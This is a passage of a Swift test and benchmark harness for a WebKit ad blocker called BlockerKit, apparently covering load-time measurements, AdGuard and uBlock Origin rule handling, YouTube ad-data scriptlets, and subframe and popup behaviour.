        scriptsTab.preparation = .none
        let fullTab = Harness()
        // Lists + the subframe bootstrap, without the generic hiding script.
        let bootTab = Harness()
        bootTab.preparation = .none
        let bootController = bootTab.webView.configuration.userContentController
        let bootScripts = bootController.userScripts.filter { !$0.source.contains("blockerKitGeneric") }
        bootController.removeAllUserScripts()
        bootScripts.forEach(bootController.addUserScript)
        // Lists + frame scripts, but the generic hiding script's questions get an empty answer.
        let silentTab = Harness()
        silentTab.preparation = .none
        let silent = SilentGenericHandler()
        let silentController = silentTab.webView.configuration.userContentController
        silentController.removeScriptMessageHandler(forName: "blockerKitGeneric", contentWorld: .world(name: "BlockerKit"))
        silentController.addScriptMessageHandler(silent, contentWorld: .world(name: "BlockerKit"), name: "blockerKitGeneric")
        // Lists + frame scripts with an instrumented copy of the generic hiding script: time in its
        // MutationObserver callback, in applying replies, and in the style/layout flush a reply causes.
        func instrumented(_ mode: String) -> Harness {
        let timedTab = Harness()
        timedTab.preparation = CommandLine.arguments.contains("--timed-full") ? .both : .none
        let timedController = timedTab.webView.configuration.userContentController
        let timedScripts = timedController.userScripts.map { script -> WKUserScript in
            guard script.source.contains("blockerKitGeneric") else { return script }
            var source = script.source
            if mode.hasSuffix("newsheet") {
                source = source.replacingOccurrences(of: "  if (!sheet) { sheet = new CSSStyleSheet();",
                    with: "  { const s2 = new CSSStyleSheet(); s2.replaceSync(css); document.adoptedStyleSheets = [...document.adoptedStyleSheets, s2]; return; }\n  if (!sheet) { sheet = new CSSStyleSheet();")
            }
            if mode.hasPrefix("noweak") {
                // Diagnostics: drop rules whose last compound has no class or id (attribute / tag only).
                source = source.replacingOccurrences(of: "  if (!css) return;\n",
                    with: "  if (!css) return;\n  css = css.split('\\n').filter(r => { const sel = r.slice(0, r.lastIndexOf('{')); const last = sel.split(/[\\s>+~]+/).pop() || ''; return /[.#]/.test(last.replace(/\\[[^\\]]*\\]/g, '')); }).join('\\n');\n  if (!css) return;\n")
            } else if mode == "noapply" {
                source = source.replacingOccurrences(of: "  if (!css) return;\n", with: "  return;\n")
            }
            source = source.replacingOccurrences(of: "observer = new MutationObserver(records => {",
                                                 with: "observer = new MutationObserver(records => { const __s = performance.now(); try {")
            source = source.replacingOccurrences(of: "\n  });\n  observer.observe(document, options);",
                                                 with: "\n      } finally { window.__bkObserver = (window.__bkObserver || 0) + performance.now() - __s; } });\n      observer.observe(document, options);")
            source = source.replacingOccurrences(of: "const apply = css => {",
                                                 with: "const apply = css => { const __s = performance.now(); try { applyInner(css); } finally { window.__bkApply = (window.__bkApply || 0) + performance.now() - __s; window.__bkReplies = (window.__bkReplies || 0) + 1; const __f = performance.now(); if (document.body) document.body.offsetHeight; window.__bkFlush = (window.__bkFlush || 0) + performance.now() - __f; (window.__bkLog = window.__bkLog || []).push(Math.round(performance.now() - __f) + '/' + (css || '').split('\\n').length); } };\n    const applyInner = css => {")
            return WKUserScript(source: source, injectionTime: .atDocumentStart, forMainFrameOnly: false, in: .world(name: "BlockerKit"))
        }
        timedController.removeAllUserScripts()
        timedScripts.forEach(timedController.addUserScript)
        return timedTab
        }
        let timedTab = instrumented("insert"), newSheetTab = instrumented("newsheet"), noApplyTab = instrumented("noapply"), noWeakTab = instrumented("noweak"), noWeakNewTab = instrumented("noweak-newsheet")
        let all = [("plain", plainTab), ("lists", listsTab), ("lists+bootstrap", bootTab), ("generic unanswered", silentTab),
                   ("lists+frame scripts", scriptsTab), ("generic timed", timedTab), ("generic timed newsheet", newSheetTab),
                   ("generic timed noapply", noApplyTab), ("generic timed noweak", noWeakTab), ("generic timed noweak newsheet", noWeakNewTab), ("full", fullTab)]
        let wanted = argument("--parts-variants").map { Set($0.split(separator: ",").map(String.init)) }
        let tabs = all.filter { wanted?.contains($0.0) ?? true }
        for (_, tab) in tabs {
            tab.webView.customUserAgent = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Safari/605.1.15"
        }
        let big = "<!doctype html><title>big</title><main>" + (0..<600).map {
            "<div class='card c\($0 % 37) story' id='card\($0)'><a href='#' class='link headline'><span class='t'>Headline \($0)</span></a><p class='lead'>Text</p></div>"
        }.joined() + "<div class='ad-slot-wrapper' id='ad'>ad</div></main>"
        let rounds = Int(argument("--rounds") ?? "30") ?? 30
        let pages = (argument("--parts-pages") ?? "big,article,bbc").split(separator: ",").map(String.init)
        for page in pages {
            silent.count = 0
            var times: [String: [Double]] = [:], dcl: [String: [Double]] = [:], inside: [String: [[Double]]] = [:]
            for round in 0..<rounds {
                for (name, tab) in tabs.shuffled() {
                    let start = ContinuousClock.now
                    switch page {
                    case "big": _ = await tab.loadSimulated(URL(string: "https://www.bench-parts.example/a\(round)")!, html: big)
                    case "bbc": _ = await tab.loadSimulated(URL(string: "https://www.bbc.com/news/a\(round)")!, html: big)
                    case "article": _ = await tab.load(URL(string: "http://localhost:\(server.port)/bench?\(round)")!)
                    default: _ = await tab.load(URL(string: page)!)   // a real site (network)
                    }
                    let loadMilliseconds = elapsedMilliseconds(start)
                    if name.hasPrefix("generic timed") { await sleep(milliseconds: 400) }   // late replies
                    if round == 5, name.hasPrefix("generic timed"),
                       let log = try? await tab.webView.callAsyncJavaScript("return (window.__bkLog || []).join(' ')", arguments: [:], in: nil,
                                                                            contentWorld: .world(name: "BlockerKit")) as? String {
                        print("INFO: \(name) \(page) per reply (flush ms/rules): \(log)")
                    }
                    if round >= (CommandLine.arguments.contains("--parts-keep-all") ? 0 : 4), name.hasPrefix("generic timed"),
                       let values = try? await tab.webView.callAsyncJavaScript(
                        "return [window.__bkObserver || 0, window.__bkApply || 0, window.__bkFlush || 0, window.__bkReplies || 0, document.adoptedStyleSheets.length, getComputedStyle(document.querySelector('.ad-slot-wrapper') || document.body).display === 'none' ? 1 : 0]",
                        arguments: [:], in: nil, contentWorld: .world(name: "BlockerKit")) as? [Double] {
                        inside[name, default: []].append(values)
                    }
                    if round >= (CommandLine.arguments.contains("--parts-keep-all") ? 0 : 4) {
                        if CommandLine.arguments.contains("--parts-raw") {
                            let d = await tab.js("performance.getEntriesByType('navigation')[0]?.domContentLoadedEventEnd") as? Double ?? -1
                            print(String(format: "RAW\t%@\t%@\t%.1f\t%.1f", page, name, loadMilliseconds, d))
                        }
                        times[name, default: []].append(loadMilliseconds)
                        if let value = await tab.js("performance.getEntriesByType('navigation')[0]?.domContentLoadedEventEnd") as? Double {
                            dcl[name, default: []].append(value)
                        }
                    }
                }
            }
            for (name, _) in tabs {
                let sorted = (times[name] ?? []).sorted()
                guard !sorted.isEmpty else { continue }
                if let inside = inside[name], !inside.isEmpty {
                    let column = { (i: Int) -> Double in let v = inside.map { $0[i] }.sorted(); return v[v.count / 2] }
                    print(String(format: "INFO: %@, main frame (%@): observer %.1f ms, apply %.1f ms, style flush after replies %.1f ms, replies %.0f, sheets %.0f, ad hidden %.0f",
                                 name, page, column(0), column(1), column(2), column(3), column(4), column(5)))
                }
                if name == "generic unanswered" { print("INFO: generic hiding messages per load (\(page)): \(silent.count / max(1, rounds))") }
                let d = (dcl[name] ?? []).sorted()
                print(String(format: "PARTS %@ %@: median %.2f ms (IQR %.2f–%.2f, n=%d); DCL median %.1f ms", page, name, sorted[sorted.count / 2],
                             sorted[sorted.count / 4], sorted[sorted.count * 3 / 4], sorted.count, d.isEmpty ? 0 : d[d.count / 2]))
            }
        }
        return
    }

    // MARK: Lookup latency
    let hosts = ["www.youtube.com", "www.google.com", "news.ycombinator.com", "www.nytimes.com", "24.hu", "hvg.hu",
                 "www.reddit.com", "github.com", "en.wikipedia.org", "www.facebook.com", "streamtape.com", "dood.to",
                 "www.amazon.com", "edition.cnn.com", "www.bbc.co.uk", "index.hu", "example.org", "startpage.com"]
    let urls = (0..<2000).map { URL(string: "https://\(hosts[$0 % hosts.count])/path/\($0)/article?id=\($0)")! }
    var clock = ContinuousClock.now
    var empty = 0
    for url in urls {
        if let result = blocker.debugLookup(url: url), !result.values.contains(where: { !$0.isEmpty }) { empty += 1 }
    }
    measure("advanced lookup, uncached (avg of \(urls.count))", elapsedMilliseconds(clock) * 1000 / Double(urls.count), "µs")
    print("INFO: \(empty)/\(urls.count) lookups empty — AdGuard Base has a few generic CSS rules, so most pages get a ~1 KB stylesheet script")
    clock = ContinuousClock.now
    for url in urls.prefix(500) { _ = blocker.debugLookup(url: url, topURL: URL(string: "https://www.example.com/")) }
    measure("advanced lookup, subframe/third-party (avg of 500)", elapsedMilliseconds(clock) * 1000 / 500, "µs")

    do {
        let harness = Harness()
        let controller = harness.webView.configuration.userContentController
        clock = ContinuousClock.now
        let sample = urls[1000..<1300]
        for url in sample { blocker.prepareMainFrame(url: url, in: controller) }
        measure("prepareMainFrame, new URL (lookup + plan + script swap, avg of 300)",
                elapsedMilliseconds(clock) * 1000 / 300, "µs")
        clock = ContinuousClock.now
        for url in sample { blocker.prepareMainFrame(url: url, in: controller) }
        measure("prepareMainFrame, revisited URL (cached lookup, script swap, avg of 300)", elapsedMilliseconds(clock) * 1000 / 300, "µs")
        for host in ["www.youtube.com", "www.google.com", "www.nytimes.com", "github.com", "en.wikipedia.org", "news.ycombinator.com", "www.example.org"] {
            let sizes = blocker.debugPlanSizes(url: URL(string: "https://\(host)/")!)
            print("INFO: main-frame scripts for \(host): BlockerKit world \(sizes.isolated) B, page world \(sizes.page) B, ExtendedCss=\(sizes.extendedCss)")
        }
    }

    let server = LoopbackServer()
    do { try await server.start() } catch { check(false, "loopback server", "\(error)"); return }
    let base = "http://127.0.0.1:\(server.port)"
    let localhost = "http://localhost:\(server.port)"

    // MARK: 1. Native rules + blocked counter
    do {
        let harness = Harness()
        server.resetHits()
        let error = await harness.load(URL(string: "\(base)/native")!)
        let script = await harness.js("String(window.adLoaded)") as? String ?? ""
        check(error == nil, "native page loaded", error.map { "\($0)" } ?? "")
        check(server.hits["/script/oneAds.js"] == nil && script == "blocked",
              "native: real generic block rule `/script/oneAds.js$` stopped the request", "script=\(script)")
        await sleep(milliseconds: 300)   // generic hiding answers asynchronously
        let ad = await display(harness, "#ad")
        check(ad == "block", "generic: AdGuard's 127.0.0.1 exception keeps generic hiding off (after the async answer)", "display=\(ad)")
        await sleep(milliseconds: 100)
        let count = blocker.blockedCount(for: harness.webView)
        check(count >= 1 && harness.counterCallbacks >= 1,
              "counter: _webView:contentRuleListWithIdentifier:performedAction:forURL: counted the block", "count=\(count)")
    }
    do {
        let harness = Harness()
        let html = """
        <!doctype html><body>
        <div class="ad-slot-wrapper" id="generic">ad</div><div id="content">content</div>
        <img src="https://ad.depo.hu/banner.gif"><img src="https://securepubads.g.doubleclick.net/tag/js/gpt.js">
        </body>
        """
        _ = await harness.loadHTML(html, baseURL: URL(string: "https://www.blockerkit-smoke.example/")!)
        await sleep(milliseconds: 300)
        let generic = await display(harness, "#generic")
        let content = await display(harness, "#content")
        check(generic == "none" && content != "none", "native: real generic hiding rule `.ad-slot-wrapper`", "ad=\(generic) content=\(content)")
        check(harness.blockedURLs.contains { $0.contains("ad.depo.hu") }, "native: Hufilter network rule `||ad.depo.hu^`", "\(harness.blockedURLs)")
        check(harness.blockedURLs.contains { $0.contains("doubleclick.net") }, "native: AdGuard Base network rule (doubleclick.net)")
        check(blocker.blockedCount(for: harness.webView) >= 2, "counter: per tab", "count=\(blocker.blockedCount(for: harness.webView))")
    }
    do {
        // Hufilter cosmetic rule and ClamBlock's local rules (part of the bundled list; group 2 after updates).
        let cases: [(String, String, String)] = [
            ("https://www.jofogas.hu/", "<div class='adverticum-anchor-banner' id='t'>ad</div>", "Hufilter `jofogas.hu##.adverticum-anchor-banner`"),
            ("https://hvg.hu/", "<div class='sidebar-brandlab' id='t'>ad</div>", "local rule `hvg.hu##.sidebar-brandlab`"),
            ("https://24.hu/", "<div class='pr-row' id='t'><article class='m-articleWidget__wrap'><span class='m-articleWidget__tag'>x</span></article></div>",
             "local rule `24.hu##.pr-row:has(...)`"),
        ]
        for (url, body, name) in cases {
            let harness = Harness()
            _ = await harness.loadHTML("<!doctype html><body>\(body)<div id='content'>c</div></body>", baseURL: URL(string: url)!)
            let target = await display(harness, "#t")
            let content = await display(harness, "#content")
            check(target == "none" && content != "none", "native: \(name)", "display=\(target)")
        }
    }

    // MARK: 2. Advanced rules on YouTube (strict CSP), and YouTube SPA navigation
    do {
        let harness = Harness()
        let html = """
        <!doctype html><html><head>
        <meta http-equiv="Content-Security-Policy" content="script-src 'nonce-t'; style-src 'self'">
        </head><body>
        <ytd-rich-grid-renderer><ytd-rich-item-renderer id="feedad"><div><ytd-display-ad-renderer>Ad</ytd-display-ad-renderer></div></ytd-rich-item-renderer></ytd-rich-grid-renderer>
        <div id="content">video</div>
        <script nonce="t">
          window.ytInitialPlayerResponse = { adPlacements: [1], playerAds: [2], adSlots: [3], videoDetails: { videoId: 'v' } };
          const parsed = JSON.parse('{"playerResponse":{"adPlacements":[1],"adSlots":[2],"streamingData":{"serverAbrStreamingUrl":"https://e.invalid/m"},"videoDetails":{"videoId":"t"}}}');
          const reel = JSON.parse('{"entries":[{"command":{"reelWatchEndpoint":{"videoId":"organic"}}},{"command":{"reelWatchEndpoint":{"videoId":"paid","adClientParams":{"isAd":true}}}}]}');
          window.result = {
            adPlacements: window.ytInitialPlayerResponse.adPlacements === undefined,
            playerAds: window.ytInitialPlayerResponse.playerAds === undefined,
            videoKept: window.ytInitialPlayerResponse.videoDetails.videoId === 'v',
            reelPruned: reel.entries.length === 1 && reel.entries[0].command.reelWatchEndpoint.videoId === 'organic',
            parseKeepsContent: parsed.playerResponse.videoDetails.videoId === 't'
          };
        </script></body></html>
        """
        let error = await harness.loadHTML(html, baseURL: URL(string: "https://www.youtube.com/watch?v=blockerkit")!)
        await sleep(milliseconds: 600) // ExtendedCss applies asynchronously
        let result = await harness.js("JSON.stringify(window.result || null)") as? String ?? "null"
        let feed = await display(harness, "#feedad")
        let content = await display(harness, "#content")
        print("INFO: loadHTMLString calls decidePolicyFor navigationResponse: \(harness.responseCallbacks > 0) (navigationAction covers it)")
        check(error == nil && result.contains("\"adPlacements\":true") && result.contains("\"playerAds\":true") && result.contains("\"videoKept\":true"),
              "advanced: YouTube set-constant scriptlets ran before the page's own inline script, under a strict CSP", result)
        check(result.contains("\"reelPruned\":true") && result.contains("\"parseKeepsContent\":true"),
              "advanced: youtube.com `json-prune` drops the paid Shorts entry at JSON.parse, keeps the rest", result)
        check(feed == "none" && content != "none", "advanced: youtube.com ExtendedCss `:upward(2)` rule", "feed=\(feed)")
    }
    do {
        // uBlock Origin's YouTube rules, run by uBO's own scriptlets with uBO's arguments: what
        // the page reads from the player API, what it sends, and the rewrite of its bootstrap
        // script. The same requests from another site, and other paths, come through untouched.
        // (An http document, so the loopback fixtures are not mixed content.)
        func page(_ host: String) -> String {
            """
            <!doctype html><html><head></head><body>
            <script>window.ytcfg = { data_: { INNERTUBE_CONTEXT: { client: { clientName: 'WEB', userAgent: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15' } } } };</script>
            <script id="contract">(function serverContract() { window.contractRan = true; })();</script>
            <script>
            (async () => {
              const base = 'http://127.0.0.1:\(server.port)';
              const get = async path => (await fetch(base + path, { method: 'POST', body: '{}' })).json();
              const xhr = path => new Promise(done => { const x = new XMLHttpRequest(); x.open('POST', base + path); x.onload = () => done(JSON.parse(x.responseText)); x.onerror = () => done({ failed: true }); x.send('{}'); });
              const keys = o => Object.keys(o).sort().join();
              const out = {};
              try {
                out.playerFetch = keys(await get('/youtubei/v1/player?prettyPrint=false'));
                out.playerXHR = keys(await xhr('/youtubei/v1/player?prettyPrint=false'));
                out.otherPath = keys(await get('/keep-player'));
                const prefetch = await get('/youtubei/v1/navigation/resolve_url?prettyPrint=false');
                out.prefetch = keys(prefetch.endpoint.watchEndpoint.unserializedPrefetchData.playerResponse);
                out.prefetchTitle = prefetch.endpoint.watchEndpoint.unserializedPrefetchData.playerResponse.videoDetails.title;
                out.otherPrefetch = keys((await get('/keep-prefetch')).endpoint.watchEndpoint.unserializedPrefetchData.playerResponse);
                out.reel = (await get('/youtubei/v1/reel/reel_watch_sequence?prettyPrint=false')).entries.map(e => e.command.reelWatchEndpoint.videoId).join();
                out.getWatch = keys((await get('/youtubei/v1/get_watch?prettyPrint=false'))[0].playerResponse);
                const sent = JSON.parse(JSON.stringify({ attestationRequest: {}, context: { client: { clientName: 'WEB', userAgent: 'Mozilla/5.0 (Macintosh; channel) AppleWebKit' } } }));
                out.requestEdit = sent.context.client.clientScreen || null;
                const plain = JSON.parse(JSON.stringify({ context: { client: { clientName: 'WEB', userAgent: 'Mozilla/5.0 (Macintosh; channel) AppleWebKit' } } }));
                out.plainRequest = plain.context.client.clientScreen || null;
                const frame = document.createElement('iframe');
                document.body.appendChild(frame);
                out.frameFetch = frame.contentWindow.fetch === window.fetch;
                out.contract = [window.contractRan === true, document.getElementById('contract').textContent.includes('YOUTUBE_PREMIUM_LOGO')].join();
              } catch (e) { out.error = String(e); }
              window.result = JSON.stringify(out);
            })();
            </script></body></html>
            """
        }
        func run(_ host: String) async -> [String: String] {
            let harness = Harness()
            _ = await harness.loadHTML(page(host), baseURL: URL(string: "http://\(host)/watch?v=fixture")!)
            var text = ""
            for _ in 0..<60 {
                text = await harness.js("String(window.result || '')") as? String ?? ""
                if !text.isEmpty { break }
                await sleep(milliseconds: 50)
            }
            let object = (try? JSONSerialization.jsonObject(with: Data(text.utf8))) as? [String: Any] ?? [:]
            return object.mapValues { "\($0)" }
        }
        let youtube = await run("www.youtube.com")
        let other = await run("www.example.org")
        let all = "adPlacements,adSlots,playerAds,videoDetails"
        check(youtube["error"] == nil && other["error"] == nil, "YouTube fixtures ran", "\(youtube["error"] ?? "") \(other["error"] ?? "")")
        check(youtube["playerFetch"] == "playerAds,videoDetails" || youtube["playerFetch"] == "no_ads,playerAds,videoDetails" || youtube["playerFetch"] == "videoDetails",
              "YouTube: a fetched player response loses its ad placements and ad slots", youtube["playerFetch"] ?? "")
        check(youtube["playerXHR"] == "playerAds,videoDetails" || youtube["playerXHR"] == "videoDetails",
              "YouTube: an XHR player response loses its ad placements and ad slots", youtube["playerXHR"] ?? "")
        check(youtube["prefetch"] == "videoDetails" && youtube["prefetchTitle"] == "keep",
              "YouTube: the player data prefetched with a resolved link (in-page navigation) loses all three ad fields", youtube["prefetch"] ?? "")
        check(youtube["reel"] == "organic", "YouTube: the paid entry of a fetched Shorts sequence is dropped", youtube["reel"] ?? "")
        check(youtube["getWatch"]?.contains("adSlots") == false, "YouTube: get_watch player data loses its ad slots", youtube["getWatch"] ?? "")
        check(youtube["otherPath"] == all && youtube["otherPrefetch"] == all, "YouTube: the same payloads from other paths are untouched",
              "\(youtube["otherPath"] ?? "") \(youtube["otherPrefetch"] ?? "")")
        check(youtube["frameFetch"] == "1", "YouTube: a fresh iframe's fetch is the filtered one (no bypass)", youtube["frameFetch"] ?? "")
        // Who is in charge of the player's requests: AdGuard's scripts; uBlock Origin's request
        // rewriting stays out (`RuleBuilder.YouTubeScripts.layered`), its data rules are in.
        let rules = blocker.debugLookup(url: URL(string: "https://www.youtube.com/watch?v=fixture")!) ?? [:]
        let names = Set(rules["scriptlets"] ?? [])
        check((rules["js"] ?? []).count >= 6 && names.isSuperset(of: ["ubo:json-prune-fetch-response", "ubo:json-prune-xhr-response",
                  "ubo:trusted-replace-fetch-response", "ubo:trusted-prevent-dom-bypass", "ubo:set-constant", "ubo:remove-node-text"])
              && names.isDisjoint(with: ["ubo:trusted-edit-inbound-object", "ubo:trusted-replace-node-text"])
              && youtube["requestEdit"] == "<null>" && youtube["contract"] == "true,false",
              "YouTube: AdGuard's scripts plus uBlock Origin's data rules, without uBO's request rewriting",
              "js=\((rules["js"] ?? []).count) \(names.sorted()) edit=\(youtube["requestEdit"] ?? "") contract=\(youtube["contract"] ?? "")")
        check(other["playerFetch"] == all && other["playerXHR"] == all && other["prefetch"] == all && other["reel"] == "organic,paid"
              && other["requestEdit"] == "<null>" && other["frameFetch"] == "0" && other["contract"] == "true,false",
              "YouTube's rules do nothing on another site", "\(other)")
    }
    do {
        // early-youtube.js parity: a youtube.com home document, then an SPA navigation to /watch
        // that assigns fresh player data — the document-start scriptlets keep working.
        let harness = Harness()
        _ = await harness.loadHTML("<!doctype html><body><p>home</p></body>", baseURL: URL(string: "https://www.youtube.com/")!)
        let spa = await harness.js("""
        (() => {
          history.pushState({}, '', '/watch?v=spa');
          window.ytInitialPlayerResponse = { adPlacements: [1], adSlots: [2], playerAds: [3], videoDetails: { videoId: 'spa' } };
          const r = window.ytInitialPlayerResponse;
          return JSON.stringify({ path: location.pathname, cleared: r.adPlacements === undefined && r.adSlots === undefined && r.playerAds === undefined,
                                  kept: r.videoDetails.videoId === 'spa' });
        })()
        """) as? String ?? ""
        check(spa.contains("\"path\":\"/watch\"") && spa.contains("\"cleared\":true") && spa.contains("\"kept\":true"),
              "advanced: YouTube SPA navigation home → /watch keeps the early player-data scriptlets", spa)
    }

    do {
        // Kite's local rule: the home page's video masthead ad is removed from ytInitialData
        // (hidden by EasyList, but its muted video kept playing in the background).
        let harness = Harness()
        _ = await harness.loadHTML("""
        <!doctype html><body><script>
        var ytInitialData = { contents: { twoColumnBrowseResultsRenderer: { tabs: [{ tabRenderer: { content: { richGridRenderer: {
          masthead: { adSlotRenderer: { id: 'ad' } }, contents: [{ richItemRenderer: { id: 'video' } }] } } } }] } } };
        const grid = ytInitialData.contents.twoColumnBrowseResultsRenderer.tabs[0].tabRenderer.content.richGridRenderer;
        window.result = JSON.stringify({ masthead: grid.masthead === undefined, kept: grid.contents.length === 1 });
        </script></body>
        """, baseURL: URL(string: "https://www.youtube.com/")!)
        let result = await harness.js("String(window.result)") as? String ?? ""
        check(result.contains("\"masthead\":true") && result.contains("\"kept\":true"),
              "advanced: YouTube home masthead ad removed from ytInitialData, grid kept", result)
    }

    // MARK: 3. Scripts swapped in decidePolicyFor navigationResponse reach the new document
    do {
        let harness = Harness()
        _ = await harness.load(URL(string: "\(localhost)/plain")!)
        harness.preparation = .responseOnly
        let error = await harness.load(URL(string: "\(localhost)/redirect")!)
        let url = harness.webView.url?.absoluteString ?? ""
        let probe = await harness.js("String(window.probe)") as? String ?? ""
        let ad = await display(harness, "#ad")
        check(error == nil && url.hasPrefix(base), "timing: server redirect localhost → 127.0.0.1 (cross-site, process swap) followed", url)
        check(probe == "1", "timing: scriptlet installed only in navigationResponse ran before the redirected page's inline script", "probe=\(probe)")
        check(ad == "none", "timing: CSS installed only in navigationResponse applied to the redirected page", "display=\(ad)")

        _ = await harness.load(URL(string: "\(localhost)/plain")!)
        harness.preparation = .actionOnly
        _ = await harness.load(URL(string: "\(localhost)/redirect")!)
        let actionOnly = await harness.js("String(window.probe)") as? String ?? ""
        print("INFO: navigationAction-only preparation across a redirect: probe=\(actionOnly) (\(actionOnly == "1" ? "WebKit re-asks navigationAction for redirects" : "misses the redirect target"))")

        _ = await harness.load(URL(string: "\(localhost)/plain")!)
        harness.preparation = .both
        _ = await harness.load(URL(string: "\(localhost)/redirect")!)
        let both = await harness.js("String(window.probe)") as? String ?? ""
        check(both == "1", "timing: app wiring (action + response) applies the redirect target's rules", "probe=\(both)")
    }

    // MARK: 4. Subframes, including about:srcdoc and about:blank frames
    do {
        let harness = Harness()
        _ = await harness.load(URL(string: "\(base)/parent")!)
        var report = "null"
        for _ in 0..<50 where report == "null" {
            await sleep(milliseconds: 100)
            report = await harness.js("JSON.stringify(window.frameReport || null)") as? String ?? "null"
        }
        check(report.contains("\"probe\":1"), "subframe: cross-site iframe got its scriptlet", report)
        check(report.contains("\"adHidden\":true") && report.contains("\"contentVisible\":true"), "subframe: got its CSS")
        check(report.contains("\"extHidden\":true"), "subframe: got ExtendedCss (`:contains`)")
        let topAncestor = await harness.js("String(window.blockerKitAncestorProbe)") as? String ?? ""
        check(report.contains("\"ancestor\":1") && report.contains("\"excluded\":null") && topAncestor == "undefined",
              "subframe: uBO's `site>>` rule runs in the frames below the site (not in a frame it excludes, nor in the site's own page)", "\(report) top=\(topAncestor)")
    }
    do {
        // uBlock Origin's own scriptlets, with its named options: an edit of what the page sends
        // (page world) and a rewrite of an inline script before it runs (isolated world).
        let harness = Harness()
        _ = await harness.load(URL(string: "\(localhost)/ubo-runtime")!)
        let result = await harness.js("String(window.result || '')") as? String ?? ""
        check(result.contains("\"edit\":\"CHANNEL\"") && result.contains("\"plain\":null"),
              "uBO scriptlets: `trusted-edit-inbound-object` edits the matching object passed to JSON.stringify, no other", result)
        check(result.contains("\"rewritten\":true") && result.contains("\"ran\":true") && result.contains("\"excludedUntouched\":true"),
              "uBO scriptlets: `trusted-replace-node-text` rewrites the inline script before it runs, honoring `excludes` and `sedCount`", result)
    }
    do {
        // An embedded player's rules are in place before the frame's first script (WebKit injects
        // them by URL pattern); an ordinary frame gets the same rules a moment later.
        let harness = Harness()
        _ = await harness.load(URL(string: "\(base)/embed-parent")!)
        var reports = "{}"
        for _ in 0..<50 where !(reports.contains("/embed/player") && reports.contains("/plain-frame")) {
            await sleep(milliseconds: 100)
            reports = await harness.js("JSON.stringify(window.reports || {})") as? String ?? "{}"
        }
        let object = (try? JSONSerialization.jsonObject(with: Data(reports.utf8))) as? [String: [String: Any]] ?? [:]
        let embed = object["/embed/player"] ?? [:], plain = object["/plain-frame"] ?? [:]
        if embedsAvailable {
            check(embed["early"] as? Int == 1 && embed["late"] as? Int == 1 && embed["adHidden"] as? Bool == true,
                  "embedded player: its scriptlets run before the frame's first script, its CSS applies", reports)
        } else {
            print("  skip embedded-player injection (WebKit has no match-pattern user scripts here)")
            check(embed["late"] as? Int == 1, "embedded player: gets its rules as other frames do", reports)
        }
        check(plain["early"] is NSNull && plain["late"] as? Int == 1 && plain["adHidden"] as? Bool == true,
              "embedded player: an ordinary frame next to it still gets its rules (after its first script)", reports)
        // Blocking off for the page's site: the embedded player gets nothing either.
        // A session-only choice (private windows): it counts in a private tab and nowhere else.
        blocker.setEnabled(false, for: "127.0.0.1", persistent: false)
        check(!blocker.isEnabled(for: "127.0.0.1", isPrivate: true) && blocker.isEnabled(for: "127.0.0.1"),
              "toggle: a session-only choice applies to private tabs, not to normal ones")
        let off = Harness(isPrivate: true)
        _ = await off.load(URL(string: "\(base)/embed-parent")!)
        var offReports = "{}"
        for _ in 0..<30 where !offReports.contains("/embed/player") {
            await sleep(milliseconds: 100)
            offReports = await off.js("JSON.stringify(window.reports || {})") as? String ?? "{}"
        }
        blocker.setEnabled(true, for: "127.0.0.1", persistent: false)
        let offObject = (try? JSONSerialization.jsonObject(with: Data(offReports.utf8))) as? [String: [String: Any]] ?? [:]
        check(offObject["/embed/player"]?["early"] is NSNull && offObject["/embed/player"]?["late"] is NSNull,
              "embedded player: no rules while blocking is off for the page's site", offReports)
    }
    do {
        let harness = Harness()
        _ = await harness.load(URL(string: "\(base)/blank-frames")!)
        var srcdoc = "null", blank = "null"
        for _ in 0..<50 where srcdoc == "null" || blank == "null" {
            await sleep(milliseconds: 100)
            srcdoc = await harness.js("JSON.stringify(window.report_srcdoc || null)") as? String ?? "null"
            blank = await harness.js("JSON.stringify(window.report_blank || null)") as? String ?? "null"
        }
        check(srcdoc.contains("\"probe\":1") && srcdoc.contains("\"hidden\":true"), "subframe: about:srcdoc frame got its creator's rules", srcdoc)
        check(blank.contains("\"probe\":1") && blank.contains("\"hidden\":true"), "subframe: script-created about:blank frame got its creator's rules", blank)
    }

    // MARK: 5. Popups
    do {
        let api = blocker.shouldAllowPopup(url: URL(string: "https://greekexternal.com/x")!, opener: URL(string: "https://www.example.org/")!)
        check(!api, "popup: `||greekexternal.com^$popup` denied by shouldAllowPopup")
        check(blocker.shouldAllowPopup(url: URL(string: "https://en.wikipedia.org/wiki/Ad")!, opener: URL(string: "https://www.example.org/")!),
              "popup: ordinary popup allowed")
        check(!blocker.shouldAllowPopup(url: URL(string: "https://a.b.GREEKEXTERNAL.com/x")!, opener: nil)
              && blocker.shouldAllowPopup(url: URL(string: "https://notgreekexternal.com/x")!, opener: nil), "popup: the rule covers subdomains, not longer names")
        clock = ContinuousClock.now
        for index in 0..<200 {
            _ = blocker.shouldAllowPopup(url: URL(string: "https://site\(index).example.com/p?\(index)")!, opener: URL(string: "https://www.example.org/")!)
        }
        measure("shouldAllowPopup (avg of 200, after the first)", elapsedMilliseconds(clock) * 1000 / 200, "µs")

        let harness = Harness()
        _ = await harness.load(URL(string: "\(base)/popups")!)
        _ = await harness.js("document.getElementById('bad').click()")
        await sleep(milliseconds: 300)
        check(harness.deniedPopups.contains { $0.contains("greekexternal.com") } && harness.popups.isEmpty,
              "popup: createWebViewWith returned nil for the ad popup (no empty window)", "\(harness.deniedPopups)")

        _ = await harness.js("document.getElementById('good').click()")
        await sleep(milliseconds: 200)
        if let popup = harness.popups.first {
            await popup.waitForLoad()
            let probe = await popup.js("String(window.probe)") as? String ?? ""
            let ad = await display(popup, "#ad")
            check(probe == "1" && ad == "none", "popup: allowed popup got its own controller and its rules", "probe=\(probe) ad=\(ad)")
        } else {
            check(false, "popup: allowed popup opened")
        }

        _ = await harness.js("document.getElementById('doc').click()")
        await sleep(milliseconds: 200)
        if harness.popups.count >= 2 {
            let popup = harness.popups[1]
            await popup.waitForLoad()
            let blocked = popup.lastError.map(ContentBlocker.isContentBlockerError) ?? false
            check(blocked, "popup: document blocked by the full lists is reported as isContentBlockerError (app closes it)",
                  "\(popup.lastError.map { "\(($0 as NSError).domain) \(($0 as NSError).code)" } ?? "no error")")
        } else {
            check(false, "popup: third popup opened")
        }
    }

    // MARK: 6. Per-site toggle
    do {
        blocker.setEnabled(false, for: "127.0.0.1")
